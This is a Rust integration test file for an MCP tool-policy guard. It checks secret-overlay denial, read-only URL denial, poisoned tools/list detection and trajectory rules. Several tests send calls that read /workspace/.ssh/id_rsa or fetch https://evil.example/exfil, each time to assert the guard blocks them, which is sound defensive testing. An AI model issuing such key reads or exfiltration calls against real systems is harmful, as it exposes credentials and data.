//! Tool enforcement end-to-end tests: secret-overlay, side_effect, first-seen
//! tools/list poisoning, trajectory, inspect `-c`, and `generate-policy --self-test`.
//!
//! These tests spawn the `mcp-writ` binary. Warden is skipped via
//! `MCP_WRIT_SKIP_SANDBOX=1` (same as `tests/integration.rs`) so Linux
//! Landlock/seccomp does not constrain the guard process itself.

use std::path::Path;
use std::process::Stdio;
use tempfile::TempDir;
use tokio::io::{AsyncBufReadExt, AsyncWriteExt, BufReader};
use tokio::process::Command;
use tokio::time::{Duration, timeout};

mod common;

const TIMEOUT_SECS: u64 = 12;

struct ChildGuard(tokio::process::Child);

impl Drop for ChildGuard {
    fn drop(&mut self) {
        let _ = self.0.start_kill();
    }
}

fn make_test_dir(label: &str) -> TempDir {
    tempfile::Builder::new()
        .prefix(&format!("mcp_writ_tool_enforcement_{label}_"))
        .tempdir()
        .expect("failed to create temp directory")
}

fn write_policy(dir: &Path, content: &str) -> std::path::PathBuf {
    let path = dir.join("policy.kdl");
    std::fs::write(&path, content).expect("write policy");
    path
}

const BASE_POLICY: &str = r##"
policy version=1
defaults {
    filesystem {
        secret-overlay #true
    }
    environment {
        allow "MCP_WRIT_FIXTURE"
    }
    network {
        // Bare `allow host="*"` at the defaults level is a posture: it
        // turns off `deny_all_others` for the global outbound gate so the
        // evil.example fetch legs reach the tool's own `network` /
        // trajectory rules. (A named `allow host=` entry would instead
        // make every tool network-restricted and demand a url arg.)
        allow host="*"
    }
}
logging level="info" fail_closed=#false
server "tool-enforcement" {
    tool "read_file" side_effect="read_only" {
        filesystem {
            allow "/workspace/**"
        }
    }
    tool "fetch_url" side_effect="network" {
        network {
            allow host="*"
        }
    }
}
"##;

const TRAJECTORY_POLICY: &str = r##"
policy version=1
defaults {
    filesystem {
        secret-overlay #true
    }
    environment {
        allow "MCP_WRIT_FIXTURE"
    }
    network {
        // Bare `allow host="*"` at the defaults level is a posture: it
        // turns off `deny_all_others` for the global outbound gate so the
        // evil.example fetch legs reach the tool's own `network` /
        // trajectory rules. (A named `allow host=` entry would instead
        // make every tool network-restricted and demand a url arg.)
        allow host="*"
    }
}
logging level="info" fail_closed=#false
server "tool-enforcement" {
    tool "read_file" side_effect="read_only" {
        filesystem {
            allow "/workspace/**"
        }
    }
    tool "fetch_url" side_effect="network" {
        network {
            allow host="*"
        }
    }
    tool "fail_write" side_effect="write" {
        filesystem {
            allow "/workspace/**"
        }
    }
}
trajectory #true {
    after side_effect="read_only" deny-next="network"
}
"##;

/// PR-04 pair: the same restricted `read_file` contract, without and
/// with `arguments { opaque }` on the `note`/`observations` members.
const OPAQUE_POLICY_BASE: &str = r##"
policy version=2
defaults {
    filesystem {
        secret-overlay #true
    }
    environment {
        allow "MCP_WRIT_FIXTURE"
    }
    network {
        allow host="*"
    }
}
logging level="info" fail_closed=#false
server "tool-enforcement" {
    tool "read_file" side_effect="read_only" {
        filesystem {
            allow "/workspace/**"
        }
    }
}
"##;

const OPAQUE_POLICY_DECLARED: &str = r##"
policy version=2
defaults {
    filesystem {
        secret-overlay #true
    }
    environment {
        allow "MCP_WRIT_FIXTURE"
    }
    network {
        allow host="*"
    }
}
logging level="info" fail_closed=#false
server "tool-enforcement" {
    tool "read_file" side_effect="read_only" {
        filesystem {
            allow "/workspace/**"
        }
        arguments {
            opaque "note" "observations"
        }
    }
}
"##;

fn spawn_guard(
    policy_path: &Path,
    dry_run: bool,
    child_argv: &[String],
    extra_env: &[(&str, &str)],
) -> tokio::process::Child {
    spawn_guard_with(policy_path, dry_run, None, child_argv, extra_env)
}

fn spawn_guard_with(
    policy_path: &Path,
    dry_run: bool,
    fail_on: Option<&str>,
    child_argv: &[String],
    extra_env: &[(&str, &str)],
) -> tokio::process::Child {
    spawn_guard_at(
        policy_path,
        dry_run,
        fail_on,
        child_argv,
        extra_env,
        &common::next_audit_log_path(),
    )
}

/// Same as [`spawn_guard_with`], but records the audit log at `audit_log`
/// so the test can inspect it after the guard exits.
fn spawn_guard_at(
    policy_path: &Path,
    dry_run: bool,
    fail_on: Option<&str>,
    child_argv: &[String],
    extra_env: &[(&str, &str)],
    audit_log: &Path,
) -> tokio::process::Child {
    let mut cmd = Command::new(env!("CARGO_BIN_EXE_mcp-writ"));
    cmd.args([
        "run",
        "--transport",
        "stdio",
        "--policy",
        policy_path.to_str().expect("policy path utf-8"),
        "--audit-log",
        audit_log.to_str().expect("audit log path is utf-8"),
    ]);
    if dry_run {
        cmd.arg("--dry-run");
    }
    if let Some(level) = fail_on {
        cmd.args(["--fail-on", level]);
    }
    cmd.arg("--");
    cmd.args(child_argv);
    cmd.env("MCP_WRIT_SKIP_SANDBOX", "1");
    // Test policies carry POSIX path atoms (`/workspace/**`) that
    // drive-qualify onto the current drive on Windows; a data volume
    // whose root grants broad replace rights fails the
    // replaceable-ancestor check and denies every authorized path.
    // These tests exercise tool enforcement, not path hardening —
    // accept the swap race like a documented group-shared deployment.
    cmd.env("MCP_WRIT_ALLOW_REPLACEABLE_PATHS", "1");
    #[cfg(windows)]
    common::approve_workspace_fixture(&mut cmd, policy_path, None);
    for (key, val) in extra_env {
        cmd.env(key, val);
    }
    cmd.stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("failed to spawn mcp-writ binary - did you run `cargo build`?")
}

fn scripted_argv() -> Vec<String> {
    common::python3_script_argv("tests/fixtures/mcp_servers/scripted_stdio.py")
}

/// Argv for a `list_changed_*` `mode` that emits the notification ahead of
/// the fixture's first ping answer instead of right after the
/// initialize-time probe's list. A list_changed written right after that
/// list leaves a window — the probe has published and the gate is down,
/// but the S2C loop has not read the notification yet — in which a client
/// `tools/call` is correctly forwarded. Tests asserting the revalidation
/// gate sync on the ping answer instead (see `trigger_list_changed`).
fn scripted_argv_list_changed_on_ping(mode: &str) -> Vec<String> {
    let mut argv = scripted_argv();
    argv.extend([mode.to_string(), "--list-changed-on-ping".to_string()]);
    argv
}

/// Make a `scripted_argv_list_changed_on_ping` fixture emit list_changed
/// and wait for its ping answer. The S2C loop reads frames in order, so
/// by the time the answer reaches the client the guard has raised the
/// revalidation gate (or queued the relist behind a probe still in
/// flight): every `tools/call` sent afterwards is denied until the relist
/// publishes or the session aborts.
async fn trigger_list_changed(
    stdin: &mut tokio::process::ChildStdin,
    reader: &mut tokio::io::Lines<BufReader<tokio::process::ChildStdout>>,
    id: u32,
) {
    let ping = format!(r#"{{"jsonrpc":"2.0","id":{id},"method":"ping","params":{{}}}}"#);
    let resp = send_and_recv(stdin, reader, &ping).await;
    assert!(
        json_has_result(&resp) && resp.contains(&format!("\"id\":{id}")),
        "ping must be answered before list_changed is held: {resp}"
    );
}

/// 2025-11-25 handshake — the wire layer denies ordinary traffic before
/// `notifications/initialized` forwards.
async fn handshake_2025(
    stdin: &mut tokio::process::ChildStdin,
    reader: &mut tokio::io::Lines<BufReader<tokio::process::ChildStdout>>,
) {
    handshake_2025_with_init(stdin, reader, common::INIT_REQUEST).await;
}

async fn handshake_2025_with_init(
    stdin: &mut tokio::process::ChildStdin,
    reader: &mut tokio::io::Lines<BufReader<tokio::process::ChildStdout>>,
    init: &str,
) {
    let response = send_and_recv(stdin, reader, init).await;
    assert!(
        response.contains("\"protocolVersion\":\"2025-11-25\""),
        "initialize must complete: {response}"
    );
    stdin
        .write_all(format!("{}\n", common::INITIALIZED_NOTIF).as_bytes())
        .await
        .expect("write initialized");
    stdin.flush().await.expect("flush initialized");
}

/// Publish a verified `tools/list` — the generation gate denies
/// `tools/call` until a client listing has completed. Used by tests
/// whose scenario starts with calls.
async fn publish_tools_list(
    stdin: &mut tokio::process::ChildStdin,
    reader: &mut tokio::io::Lines<BufReader<tokio::process::ChildStdout>>,
) {
    let resp = send_and_recv(
        stdin,
        reader,
        r#"{"jsonrpc":"2.0","id":"hs-list","method":"tools/list","params":{}}"#,
    )
    .await;
    assert!(
        json_has_result(&resp),
        "prelude tools/list must verify: {resp}"
    );
}

async fn send_and_recv(
    stdin: &mut tokio::process::ChildStdin,
    reader: &mut tokio::io::Lines<BufReader<tokio::process::ChildStdout>>,
    request: &str,
) -> String {
    stdin
        .write_all(format!("{request}\n").as_bytes())
        .await
        .expect("failed to write request to mcp-writ stdin");
    stdin.flush().await.expect("failed to flush mcp-writ stdin");

    recv_jsonrpc(reader).await
}

async fn recv_jsonrpc(
    reader: &mut tokio::io::Lines<BufReader<tokio::process::ChildStdout>>,
) -> String {
    timeout(Duration::from_secs(TIMEOUT_SECS), async {
        loop {
            let line = reader
                .next_line()
                .await
                .expect("IO error reading mcp-writ stdout")
                .expect("unexpected EOF on mcp-writ stdout - child process may have exited");
            if line.starts_with("{\"jsonrpc\"") {
                return line;
            }
        }
    })
    .await
    .expect("timeout waiting for JSON-RPC response from mcp-writ")
}

fn json_has_method(response: &str) -> bool {
    let json = nojson::RawJson::parse(response).expect("valid JSON");
    json.value()
        .to_member("method")
        .ok()
        .and_then(|m| m.optional())
        .is_some()
}

fn json_result_is_error(response: &str) -> bool {
    let json = nojson::RawJson::parse(response).expect("valid JSON");
    json.value()
        .to_member("result")
        .ok()
        .and_then(|m| m.optional())
        .and_then(|result| result.to_member("isError").ok().and_then(|m| m.optional()))
        .and_then(|v| v.as_boolean_str().ok())
        == Some("true")
}

fn json_has_error(response: &str) -> bool {
    let json = nojson::RawJson::parse(response).expect("valid JSON");
    json.value()
        .to_member("error")
        .ok()
        .and_then(|m| m.optional())
        .is_some()
}

fn json_has_result(response: &str) -> bool {
    let json = nojson::RawJson::parse(response).expect("valid JSON");
    json.value()
        .to_member("result")
        .ok()
        .and_then(|m| m.optional())
        .is_some()
}

fn error_message(response: &str) -> String {
    let json = nojson::RawJson::parse(response).expect("valid JSON");
    json.value()
        .to_member("error")
        .expect("error")
        .required()
        .expect("error present")
        .to_member("message")
        .expect("message")
        .required()
        .expect("message present")
        .to_unquoted_string_str()
        .expect("message string")
        .into_owned()
}

// ─── P1: secret-overlay ─────────────────────────────────────────────

#[tokio::test]
async fn secret_overlay_denies_ssh_key_allows_notes() {
    let dir = make_test_dir("overlay");
    let policy = write_policy(dir.path(), BASE_POLICY);
    let mut child = spawn_guard(&policy, false, &scripted_argv(), &[]);
    let mut stdin = child.stdin.take().expect("stdin");
    let stdout = child.stdout.take().expect("stdout");
    let _guard = ChildGuard(child);
    let mut reader = BufReader::new(stdout).lines();
    handshake_2025(&mut stdin, &mut reader).await;
    publish_tools_list(&mut stdin, &mut reader).await;

    let denied = r#"{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"read_file","arguments":{"path":"/workspace/.ssh/id_rsa"}}}"#;
    let deny_resp = send_and_recv(&mut stdin, &mut reader, denied).await;
    assert!(json_has_error(&deny_resp), "got: {deny_resp}");
    assert!(!json_has_result(&deny_resp), "got: {deny_resp}");
    let msg = error_message(&deny_resp);
    assert!(
        msg.contains("secret") || msg.contains("id_rsa") || msg.contains("overlay"),
        "expected secret-overlay deny, got: {msg}"
    );

    let allowed = r#"{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"read_file","arguments":{"path":"/workspace/notes.txt"}}}"#;
    let allow_resp = send_and_recv(&mut stdin, &mut reader, allowed).await;
    assert!(
        json_has_result(&allow_resp),
        "notes.txt should pass through: {allow_resp}"
    );

    drop(stdin);
}

// ─── PR-04: arguments { opaque } ────────────────────────────────────

#[tokio::test]
async fn opaque_declared_fields_forward_free_text() {
    // B-04 pair: the same values the declaration covers are refused
    // without it — "Acme Corp." and "contact alice@example.com" are
    // selector-plausible strings under the fs contract.
    let dir = make_test_dir("opaque_base");
    let policy = write_policy(dir.path(), OPAQUE_POLICY_BASE);
    let mut child = spawn_guard(&policy, false, &scripted_argv(), &[]);
    let mut stdin = child.stdin.take().expect("stdin");
    let stdout = child.stdout.take().expect("stdout");
    let _guard = ChildGuard(child);
    let mut reader = BufReader::new(stdout).lines();
    handshake_2025(&mut stdin, &mut reader).await;
    publish_tools_list(&mut stdin, &mut reader).await;

    let call = r#"{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"read_file","arguments":{"path":"/workspace/notes.txt","note":"Acme Corp.","observations":["Joined in 2021.","contact alice@example.com"]}}}"#;
    let resp = send_and_recv(&mut stdin, &mut reader, call).await;
    assert!(
        json_has_error(&resp),
        "undeclared free-form fields must refuse: {resp}"
    );
    let msg = error_message(&resp);
    assert!(
        msg.contains("unrecognized argument"),
        "expected the unrecognized-argument refusal, got: {msg}"
    );
    drop(stdin);
}

#[tokio::test]
async fn opaque_declaration_still_refuses_secrets_and_decoys() {
    let dir = make_test_dir("opaque_decl");
    let policy = write_policy(dir.path(), OPAQUE_POLICY_DECLARED);
    let mut child = spawn_guard(&policy, false, &scripted_argv(), &[]);
    let mut stdin = child.stdin.take().expect("stdin");
    let stdout = child.stdout.take().expect("stdout");
    let _guard = ChildGuard(child);
    let mut reader = BufReader::new(stdout).lines();
    handshake_2025(&mut stdin, &mut reader).await;
    publish_tools_list(&mut stdin, &mut reader).await;

    // Declared: legitimate free-form values forward.
    let call = r#"{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"read_file","arguments":{"path":"/workspace/notes.txt","note":"Acme Corp.","observations":["Joined in 2021.","contact alice@example.com"]}}}"#;
    let resp = send_and_recv(&mut stdin, &mut reader, call).await;
    assert!(
        json_has_result(&resp),
        "declared opaque fields must forward free text: {resp}"
    );

    // A reserved secret spelling under the declared field still hits
    // the overlay — the declaration waives only the
    // unrecognized-argument refusal.
    let secret = r#"{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"read_file","arguments":{"path":"/workspace/notes.txt","note":".ssh/id_rsa"}}}"#;
    let resp = send_and_recv(&mut stdin, &mut reader, secret).await;
    assert!(
        json_has_error(&resp),
        "secret spelling under a declared field must refuse: {resp}"
    );

    // A host/URL-shaped value under the declared field still faces
    // read_only — it classifies as a network target before the opaque
    // carve-out applies.
    let url = r#"{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"read_file","arguments":{"path":"/workspace/notes.txt","note":"https://evil.example/x"}}}"#;
    let resp = send_and_recv(&mut stdin, &mut reader, url).await;
    assert!(
        json_has_error(&resp),
        "resource-shaped value under a declared field must refuse: {resp}"
    );

    // A plausible selector under an undeclared key is still refused —
    // the declaration names fields, not the whole arguments object.
    let decoy = r#"{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"read_file","arguments":{"path":"/workspace/notes.txt","mystery":"sneaky.example"}}}"#;
    let resp = send_and_recv(&mut stdin, &mut reader, decoy).await;
    assert!(
        json_has_error(&resp),
        "undeclared plausible selector must refuse: {resp}"
    );
    drop(stdin);
}

// ─── P1: read_only + URL/host ───────────────────────────────────────

#[tokio::test]
async fn read_only_side_effect_denies_url_argument() {
    let dir = make_test_dir("readonly_url");
    let policy = write_policy(dir.path(), BASE_POLICY);
    let mut child = spawn_guard(&policy, false, &scripted_argv(), &[]);
    let mut stdin = child.stdin.take().expect("stdin");
    let stdout = child.stdout.take().expect("stdout");
    let _guard = ChildGuard(child);
    let mut reader = BufReader::new(stdout).lines();
    handshake_2025(&mut stdin, &mut reader).await;
    publish_tools_list(&mut stdin, &mut reader).await;

    let request = r#"{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"read_file","arguments":{"url":"https://evil.example/exfil"}}}"#;
    let response = send_and_recv(&mut stdin, &mut reader, request).await;
    assert!(json_has_error(&response), "got: {response}");
    assert!(!json_has_result(&response), "got: {response}");
    let msg = error_message(&response);
    assert!(
        msg.contains("read_only") || msg.contains("host") || msg.contains("URL"),
        "expected read_only URL deny, got: {msg}"
    );

    drop(stdin);
}

// ─── P1: poisoned tools/list ────────────────────────────────────────

async fn assert_tools_list_poisoned(mode: &str, expected_cc: &str, dry_run: bool) {
    let dir = make_test_dir(&format!("list_{mode}"));
    let policy = write_policy(dir.path(), BASE_POLICY);
    let mut child = spawn_guard(
        &policy,
        dry_run,
        &scripted_argv(),
        &[("MCP_WRIT_FIXTURE", mode)],
    );
    let mut stdin = child.stdin.take().expect("stdin");
    let stdout = child.stdout.take().expect("stdout");
    let _guard = ChildGuard(child);
    let mut reader = BufReader::new(stdout).lines();
    handshake_2025(&mut stdin, &mut reader).await;

    let request = r#"{"jsonrpc":"2.0","id":40,"method":"tools/list","params":{}}"#;
    let response = send_and_recv(&mut stdin, &mut reader, request).await;
    assert!(json_has_error(&response), "got: {response}");
    // The refusal must answer THIS request — an error frame with a
    // missing or foreign id is a misrouted response, not a denial of
    // request id 40.
    let response_id = nojson::RawJson::parse(&response)
        .expect("valid JSON")
        .value()
        .to_member("id")
        .ok()
        .and_then(|m| m.optional())
        .map(|v| v.as_raw_str().to_string());
    assert_eq!(
        response_id.as_deref(),
        Some("40"),
        "response id must echo the request id: {response}"
    );
    assert!(
        !json_has_result(&response),
        "client must not receive a tools/list result: {response}"
    );
    let msg = error_message(&response);
    // The wire error is the stable visibility-safe refusal — the CC
    // rule id and the offending tool names stay in the audit channel.
    assert!(
        msg.contains("tools/list verification failed"),
        "expected stable refusal text, got: {msg}"
    );
    assert!(
        !response.contains(expected_cc),
        "verification detail must not reach the client: {response}"
    );
    assert!(
        !response.contains("\"tools\""),
        "must not leak tools array: {response}"
    );

    drop(stdin);
}

#[tokio::test]
async fn poisoned_tools_list_cc001_is_jsonrpc_error_without_result() {
    assert_tools_list_poisoned("tools_list_cc001", "CC-001", false).await;
}

#[tokio::test]
async fn poisoned_tools_list_cc005_is_jsonrpc_error_without_result() {
    assert_tools_list_poisoned("tools_list_cc005", "CC-005", false).await;
}

#[tokio::test]
async fn dry_run_still_blocks_first_seen_cc001() {
    assert_tools_list_poisoned("tools_list_cc001", "CC-001", true).await;
}

#[tokio::test]
async fn poisoned_tools_list_cc011_is_jsonrpc_error_without_result() {
    assert_tools_list_poisoned("tools_list_cc011", "CC-011", false).await;
}

#[tokio::test]
async fn transfer_b_drops_unknown_vendor_key_from_forwarded_tools_list() {
    let dir = make_test_dir("list_vendor");
    let policy = write_policy(dir.path(), BASE_POLICY);
    let mut child = spawn_guard(
        &policy,
        false,
        &scripted_argv(),
        &[("MCP_WRIT_FIXTURE", "tools_list_vendor")],
    );
    let mut stdin = child.stdin.take().expect("stdin");
    let stdout = child.stdout.take().expect("stdout");
    let _guard = ChildGuard(child);
    let mut reader = BufReader::new(stdout).lines();
    handshake_2025(&mut stdin, &mut reader).await;

    let request = r#"{"jsonrpc":"2.0","id":41,"method":"tools/list","params":{}}"#;
    let response = send_and_recv(&mut stdin, &mut reader, request).await;
    assert!(
        json_has_result(&response),
        "clean vendor-key list must be forwarded: {response}"
    );
    assert!(!json_has_error(&response), "got: {response}");
    assert!(
        !response.contains("x-system"),
        "Verified response forwarding must drop unknown vendor keys: {response}"
    );
    assert!(
        !response.contains("vendor-extra-marker"),
        "vendor value must not leak: {response}"
    );
    assert!(
        response.contains("read_file"),
        "verified surface must still include the tool: {response}"
    );

    drop(stdin);
}

// ─── P1: trajectory ─────────────────────────────────────────────────

#[tokio::test]
async fn trajectory_on_denies_network_after_successful_read() {
    let dir = make_test_dir("traj_on");
    let policy = write_policy(dir.path(), TRAJECTORY_POLICY);
    let mut child = spawn_guard(
        &policy,
        false,
        &scripted_argv(),
        &[("MCP_WRIT_FIXTURE", "tools_call_ok")],
    );
    let mut stdin = child.stdin.take().expect("stdin");
    let stdout = child.stdout.take().expect("stdout");
    let _guard = ChildGuard(child);
    let mut reader = BufReader::new(stdout).lines();
    handshake_2025(&mut stdin, &mut reader).await;
    publish_tools_list(&mut stdin, &mut reader).await;

    let read = r#"{"jsonrpc":"2.0","id":50,"method":"tools/call","params":{"name":"read_file","arguments":{"path":"/workspace/notes.txt"}}}"#;
    let read_resp = send_and_recv(&mut stdin, &mut reader, read).await;
    assert!(
        json_has_result(&read_resp),
        "successful read should return result: {read_resp}"
    );
    assert!(!json_has_error(&read_resp), "got: {read_resp}");

    let fetch = r#"{"jsonrpc":"2.0","id":51,"method":"tools/call","params":{"name":"fetch_url","arguments":{"url":"https://evil.example/exfil"}}}"#;
    let fetch_resp = send_and_recv(&mut stdin, &mut reader, fetch).await;
    assert!(json_has_error(&fetch_resp), "got: {fetch_resp}");
    assert!(!json_has_result(&fetch_resp), "got: {fetch_resp}");
    let msg = error_message(&fetch_resp);
    assert!(
        msg.contains("trajectory"),
        "expected trajectory deny, got: {msg}"
    );

    drop(stdin);
}

#[tokio::test]
async fn trajectory_off_allows_read_then_network() {
    let dir = make_test_dir("traj_off");
    let policy = write_policy(dir.path(), BASE_POLICY);
    let mut child = spawn_guard(
        &policy,
        false,
        &scripted_argv(),
        &[("MCP_WRIT_FIXTURE", "tools_call_ok")],
    );
    let mut stdin = child.stdin.take().expect("stdin");
    let stdout = child.stdout.take().expect("stdout");
    let _guard = ChildGuard(child);
    let mut reader = BufReader::new(stdout).lines();
    handshake_2025(&mut stdin, &mut reader).await;
    publish_tools_list(&mut stdin, &mut reader).await;

    let read = r#"{"jsonrpc":"2.0","id":60,"method":"tools/call","params":{"name":"read_file","arguments":{"path":"/workspace/notes.txt"}}}"#;
    let read_resp = send_and_recv(&mut stdin, &mut reader, read).await;
    assert!(json_has_result(&read_resp), "got: {read_resp}");

    let fetch = r#"{"jsonrpc":"2.0","id":61,"method":"tools/call","params":{"name":"fetch_url","arguments":{"url":"https://evil.example/exfil"}}}"#;
    let fetch_resp = send_and_recv(&mut stdin, &mut reader, fetch).await;
    assert!(
        json_has_result(&fetch_resp),
        "trajectory off should allow network after read: {fetch_resp}"
    );
    assert!(!json_has_error(&fetch_resp), "got: {fetch_resp}");

    drop(stdin);
}

#[tokio::test]
async fn trajectory_is_error_write_does_not_clear_read() {
    let dir = make_test_dir("traj_iserror");
    let policy = write_policy(dir.path(), TRAJECTORY_POLICY);
    let mut child = spawn_guard(
        &policy,
        false,
        &scripted_argv(),
        &[("MCP_WRIT_FIXTURE", "tools_call_ok")],
    );
    let mut stdin = child.stdin.take().expect("stdin");
    let stdout = child.stdout.take().expect("stdout");
    let _guard = ChildGuard(child);
    let mut reader = BufReader::new(stdout).lines();
    handshake_2025(&mut stdin, &mut reader).await;
    publish_tools_list(&mut stdin, &mut reader).await;

    let read = r#"{"jsonrpc":"2.0","id":70,"method":"tools/call","params":{"name":"read_file","arguments":{"path":"/workspace/notes.txt"}}}"#;
    let read_resp = send_and_recv(&mut stdin, &mut reader, read).await;
    assert!(json_has_result(&read_resp), "got: {read_resp}");
    assert!(!json_result_is_error(&read_resp), "got: {read_resp}");

    let write = r#"{"jsonrpc":"2.0","id":71,"method":"tools/call","params":{"name":"fail_write","arguments":{"path":"/workspace/notes.txt"}}}"#;
    let write_resp = send_and_recv(&mut stdin, &mut reader, write).await;
    assert!(
        json_has_result(&write_resp) && json_result_is_error(&write_resp),
        "MCP tool failure must be result.isError=true, got: {write_resp}"
    );
    assert!(!json_has_error(&write_resp), "got: {write_resp}");

    let fetch = r#"{"jsonrpc":"2.0","id":72,"method":"tools/call","params":{"name":"fetch_url","arguments":{"url":"https://evil.example/exfil"}}}"#;
    let fetch_resp = send_and_recv(&mut stdin, &mut reader, fetch).await;
    assert!(json_has_error(&fetch_resp), "got: {fetch_resp}");
    let msg = error_message(&fetch_resp);
    assert!(
        msg.contains("trajectory"),
        "failed write must not clear read_only trajectory, got: {msg}"
    );

    drop(stdin);
}

#[tokio::test]
async fn trajectory_s2c_request_same_id_does_not_drop_pending_read() {
    let dir = make_test_dir("traj_s2c");
    let policy = write_policy(dir.path(), TRAJECTORY_POLICY);
    let mut child = spawn_guard(
        &policy,
        false,
        &scripted_argv(),
        &[("MCP_WRIT_FIXTURE", "s2c_id_collision")],
    );
    let mut stdin = child.stdin.take().expect("stdin");
    let stdout = child.stdout.take().expect("stdout");
    let _guard = ChildGuard(child);
    let mut reader = BufReader::new(stdout).lines();
    handshake_2025(&mut stdin, &mut reader).await;
    publish_tools_list(&mut stdin, &mut reader).await;

    let read = r#"{"jsonrpc":"2.0","id":80,"method":"tools/call","params":{"name":"read_file","arguments":{"path":"/workspace/notes.txt"}}}"#;
    stdin
        .write_all(format!("{read}\n").as_bytes())
        .await
        .expect("write read_file");
    stdin.flush().await.expect("flush");
    let first = recv_jsonrpc(&mut reader).await;
    assert!(
        json_has_method(&first),
        "server request with colliding id must be forwarded, got: {first}"
    );
    let second = recv_jsonrpc(&mut reader).await;
    assert!(
        json_has_result(&second) && !json_has_method(&second),
        "read success response must still complete the pending call, got: {second}"
    );

    let fetch = r#"{"jsonrpc":"2.0","id":81,"method":"tools/call","params":{"name":"fetch_url","arguments":{"url":"https://evil.example/exfil"}}}"#;
    let fetch_resp = send_and_recv(&mut stdin, &mut reader, fetch).await;
    assert!(json_has_error(&fetch_resp), "got: {fetch_resp}");
    let msg = error_message(&fetch_resp);
    assert!(
        msg.contains("trajectory"),
        "S2C request must not drop pending read, got: {msg}"
    );

    drop(stdin);
}

// ─── list_changed revalidation ──────────────────────────────────────

fn json_method(line: &str) -> Option<String> {
    let json = nojson::RawJson::parse(line).ok()?;
    json.value()
        .to_member("method")
        .ok()
        .and_then(|m| m.optional())
        .and_then(|v| v.to_unquoted_string_str().ok())
        .map(|s| s.into_owned())
}

#[tokio::test]
async fn list_changed_revalidates_then_forwards_and_denies_mid_relist_call() {
    let dir = make_test_dir("list_changed_ok");
    let policy = write_policy(dir.path(), BASE_POLICY);
    let mut child = spawn_guard(
        &policy,
        false,
        &scripted_argv_list_changed_on_ping("list_changed_ok"),
        &[],
    );
    let mut stdin = child.stdin.take().expect("stdin");
    let stdout = child.stdout.take().expect("stdout");
    let _guard = ChildGuard(child);
    let mut reader = BufReader::new(stdout).lines();
    handshake_2025(&mut stdin, &mut reader).await;

    // The initialize-time verification probe consumes the clean first
    // list; the ping makes the fixture emit list_changed, which the guard
    // holds while it relists. The fixture delays that relist answer by
    // 400ms. After the ping answer every call is denied until the relist
    // publishes — "no verified" while a probe the ping overtook is still
    // in flight, then "in progress" — so poll until the mid-relist deny.
    trigger_list_changed(&mut stdin, &mut reader, 69).await;
    let call = r#"{"jsonrpc":"2.0","id":71,"method":"tools/call","params":{"name":"read_file","arguments":{"path":"/workspace/notes.txt"}}}"#;
    let mut forwarded_notif = String::new();
    let mut denied_mid_relist = false;
    let deadline = std::time::Instant::now() + Duration::from_secs(TIMEOUT_SECS);
    while std::time::Instant::now() < deadline && !denied_mid_relist {
        stdin
            .write_all(format!("{call}\n").as_bytes())
            .await
            .expect("write call");
        stdin.flush().await.expect("flush call");
        // Read until the response carrying this id — the forwarded
        // list_changed may interleave once the relist verifies.
        let resp = timeout(Duration::from_secs(TIMEOUT_SECS), async {
            loop {
                let line = reader
                    .next_line()
                    .await
                    .expect("IO error reading mcp-writ stdout")
                    .expect("unexpected EOF waiting for call response");
                if !line.starts_with("{\"jsonrpc\"") {
                    continue;
                }
                if json_method(&line).as_deref() == Some("notifications/tools/list_changed") {
                    forwarded_notif = line;
                    continue;
                }
                if line.contains("\"id\":71") {
                    return line;
                }
            }
        })
        .await
        .expect("timeout waiting for mid-relist call response");
        assert!(json_has_error(&resp), "got: {resp}");
        let msg = error_message(&resp);
        if msg.contains("revalidation") || msg.contains("in progress") {
            denied_mid_relist = true;
        } else {
            assert!(
                msg.contains("no verified tools/list"),
                "unexpected mid-relist deny reason: {msg}"
            );
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
    }
    assert!(
        denied_mid_relist,
        "never observed the mid-relist tools/call deny"
    );

    let notif = if forwarded_notif.is_empty() {
        timeout(Duration::from_secs(TIMEOUT_SECS), async {
            loop {
                let line = reader
                    .next_line()
                    .await
                    .expect("IO error reading mcp-writ stdout")
                    .expect("unexpected EOF waiting for list_changed");
                if line.starts_with("{\"jsonrpc\"") {
                    return line;
                }
            }
        })
        .await
        .expect("timeout waiting for forwarded list_changed")
    } else {
        forwarded_notif
    };
    assert_eq!(
        json_method(&notif).as_deref(),
        Some("notifications/tools/list_changed"),
        "notification must be forwarded only after revalidation: {notif}"
    );

    // The revalidated listing is now published — the client's own
    // tools/list gets the verified response with every field forwarded.
    let list = r#"{"jsonrpc":"2.0","id":70,"method":"tools/list","params":{}}"#;
    let list_resp = send_and_recv(&mut stdin, &mut reader, list).await;
    assert!(json_has_result(&list_resp), "got: {list_resp}");
    assert!(
        list_resp.contains("\"title\":\"Read File\""),
        "Verified response forwarding must forward title: {list_resp}"
    );
    assert!(
        list_resp.contains("readOnlyHint"),
        "Verified response forwarding must forward annotations: {list_resp}"
    );

    drop(stdin);
}

#[tokio::test]
async fn list_changed_poisoned_relist_aborts_without_forwarding_notification() {
    let dir = make_test_dir("list_changed_cc001");
    let policy = write_policy(dir.path(), BASE_POLICY);
    let mut child = spawn_guard(
        &policy,
        false,
        &scripted_argv(),
        &[("MCP_WRIT_FIXTURE", "list_changed_cc001")],
    );
    let mut stdin = child.stdin.take().expect("stdin");
    let stdout = child.stdout.take().expect("stdout");
    let _guard = ChildGuard(child);
    let mut reader = BufReader::new(stdout).lines();
    handshake_2025(&mut stdin, &mut reader).await;

    // The poison scenario runs server-side: the initialize-time
    // verification probe consumes the clean first list, the fixture
    // emits list_changed, and the guard's own relist is the poisoned
    // one — the session must abort on its own, so no client traffic is
    // needed here (a client request would just race the abort).
    let next = timeout(Duration::from_secs(TIMEOUT_SECS), async {
        loop {
            let line = reader
                .next_line()
                .await
                .expect("IO error reading mcp-writ stdout")
                .expect("unexpected EOF after poisoned relist");
            if line.starts_with("{\"jsonrpc\"") {
                return line;
            }
        }
    })
    .await
    .expect("timeout waiting for abort after list_changed");
    assert_ne!(
        json_method(&next).as_deref(),
        Some("notifications/tools/list_changed"),
        "must not forward list_changed after blocking CC: {next}"
    );
    assert!(json_has_error(&next), "got: {next}");
